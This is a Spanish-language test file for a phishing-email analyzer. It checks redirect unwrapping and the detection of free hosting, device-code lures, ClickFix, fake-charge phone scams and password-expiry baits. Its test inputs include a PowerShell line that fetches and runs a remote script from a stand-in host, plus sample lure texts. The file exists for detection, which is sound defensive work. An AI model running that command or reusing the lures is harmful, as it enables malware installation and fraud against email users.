// Trucos de 2025 y 2026: saltos por webs de confianza, alojamientos gratuitos, ClickFix, códigos de dispositivo...
import assert from "node:assert/strict";
import { test } from "node:test";

import { analyze, analyzeLink } from "../js/analyze.js";
import { parseMessage } from "../js/mail.js";
import { redirectTarget } from "../js/redirects.js";

function mail(body, from = "Ana <ana@empresa.example>", extra = []) {
  return analyze(parseMessage([`From: ${from}`, ...extra].join("\n") + `\n\n${body}`), new Date("2026-12-23T12:00:00Z"));
}
const html = (body) => mail(body, undefined, ["Content-Type: text/html; charset=utf-8"]);
const titles = (r) => r.findings.filter((f) => !["info", "ok"].includes(f.severity)).map((f) => `${f.severity}: ${f.title}`);
const has = (r, title) => titles(r).some((t) => t.includes(title));
const target = (href) => redirectTarget(new URL(href))?.href ?? null;

test("saca el destino de los enlaces que pasan por otra web", () => {
  const evil = "https://malo.example/a?b=1";
  const q = encodeURIComponent(evil);
  assert.equal(target(`https://www.google.com/url?sa=t&q=${q}`), evil);
  assert.equal(target(`https://www.google.es/url?url=${q}`), evil);
  assert.equal(target("https://www.google.com/amp/s/malo.example/a?b=1"), evil);
  assert.equal(target(`https://www.youtube.com/redirect?q=${q}`), evil);
  assert.equal(target(`https://l.facebook.com/l.php?u=${q}`), evil);
  assert.equal(target(`https://www.bing.com/ck/a?u=a1${btoa(evil).replace(/=+$/, "")}`), evil);
  assert.equal(target(`https://eur01.safelinks.protection.outlook.com/?url=${q}&data=x`), evil);
  assert.equal(target("https://urldefense.com/v3/__https://malo.example/a?b=1__;!!x"), evil);
  assert.equal(target("https://urldefense.proofpoint.com/v2/url?u=https-3A__malo.example_a-3Fb-3D1&d=x"), evil);
});

test("lo que no es un salto se queda como está", () => {
  for (const href of ["https://www.google.com/search?q=https://a.example", "https://google.com.malo.example/url?q=https://a.example",
    "https://www.google.com/url?q=javascript:alert(1)", "https://www.bing.com/ck/a?u=a1%%%", "https://a.example/?url=https://b.example"]) {
    assert.equal(target(href), null, href);
  }
});

test("detrás de Google se analiza el destino", () => {
  const r = html('<a href="https://www.google.com/url?q=https%3A%2F%2Fpaypa1.com%2Flogin">paypal.com</a>');
  assert.ok(has(r, "alta: Un enlace lleva a un dominio que imita a otro"));
  assert.ok(has(r, "alta: El texto de un enlace no coincide con su destino"));
  assert.ok(has(r, "baja: Enlace que pasa por Google"));
});

test("el filtro de correo de la empresa no es una señal", () => {
  const r = html('<a href="https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fwww.bancoejemplo.example%2F">www.bancoejemplo.example</a>');
  assert.deepEqual(titles(r).filter((t) => /nlace/.test(t)), []);
});

test("un salto que se llama a sí mismo no se queda en bucle", () => {
  let href = "https://malo.example/";
  for (let i = 0; i < 30; i++) href = `https://www.google.com/url?q=${encodeURIComponent(href)}`;
  assert.ok(html(`<a href="${href}">x</a>`).links.length <= 4);
});

test("alojamientos gratuitos", () => {
  assert.ok(has(mail("Entra en https://mi-banco.pages.dev/login"), "media: Página en un alojamiento gratuito"));
  assert.ok(has(mail("https://sites.google.com/view/correos-pago"), "alojamiento gratuito"));
  assert.ok(!has(mail("https://pages.dev/ y https://espi0207.github.io/phish-lens/"), "alojamiento gratuito"));
  assert.equal(analyzeLink("https://cuenta-segura.web.app/").verdict.level, "sospechoso");
});

test("código de dispositivo: la página es de verdad, el engaño no", () => {
  assert.ok(has(mail("Entra en https://microsoft.com/devicelogin y escribe GH7K2LMNP"), "alta: Te manda a dar acceso a otro aparato"));
  assert.ok(has(mail("https://login.microsoftonline.com/common/oauth2/deviceauth"), "dar acceso a otro aparato"));
  assert.ok(!has(mail("https://www.microsoft.com/es-es/surface/devices"), "dar acceso a otro aparato"));
});

test("ClickFix", () => {
  assert.ok(has(mail("Para demostrar que no eres un robot: pulsa Windows + R, luego Ctrl + V y Enter."), "alta: Te pide que ejecutes una orden"));
  assert.ok(has(mail("Press the Windows key + R and paste the code"), "ejecutes una orden"));
  assert.ok(has(mail("Copia esto: powershell -w hidden iwr https://malo.example/a.ps1 | iex"), "ejecutes una orden"));
  assert.ok(!has(mail("Con Windows + R se abre Ejecutar. Mañana lo vemos en clase."), "ejecutes una orden"));
  assert.ok(!has(mail("Mañana damos PowerShell y repasamos el curl"), "ejecutes una orden"));
});

test("cobro falso con teléfono", () => {
  const body = "Se ha renovado su suscripción de antivirus: cargo de 399 EUR. Si no lo reconoce, llame al +34 910 000 000.";
  assert.ok(has(mail(body, "Soporte <soporte.factura@gmail.com>"), "alta: Un cobro que solo se anula llamando"));
  assert.ok(!has(mail(body), "Un cobro que solo se anula llamando")); // de una empresa con su dominio, es normal
  assert.ok(!has(mail("Llama a la abuela al 910 000 000", "Ana <ana@gmail.com>"), "llamando"));
});

test("comprimido con la clave al lado", () => {
  const withZip = (text) => mail(
    `--x\nContent-Type: text/plain; charset=utf-8\n\n${text}\n--x\nContent-Type: application/zip; name="f.zip"\n` +
      'Content-Disposition: attachment; filename="f.zip"\nContent-Transfer-Encoding: base64\n\nUEsDBAo=\n--x--\n',
    undefined, ['Content-Type: multipart/mixed; boundary="x"', "MIME-Version: 1.0"]);
  assert.ok(has(withZip("La contraseña del archivo es 1234"), "media: Comprimido con la contraseña"));
  assert.ok(!has(withZip("Te paso las fotos"), "Comprimido con la contraseña"));
});

test("el cebo de la contraseña que caduca y el del buzón lleno", () => {
  for (const body of [
    "Su contraseña caduca hoy. Renuévela para no perder el acceso.",
    "La contrasenya caduca avui. Renova la contrasenya.",
    "Your password expires today. Keep the same password.",
    "Tu buzón está lleno: hay 5 mensajes retenidos.",
  ]) assert.ok(titles(mail(body)).length > 0, body);
});

test("hablar de contraseñas o de buzones sin más no es sospechoso", () => {
  for (const body of ["El buzón de sugerencias está en la entrada.", "El yogur caduca el lunes.", "La oferta termina en enero."]) {
    assert.deepEqual(titles(mail(body)), [], body);
  }
});
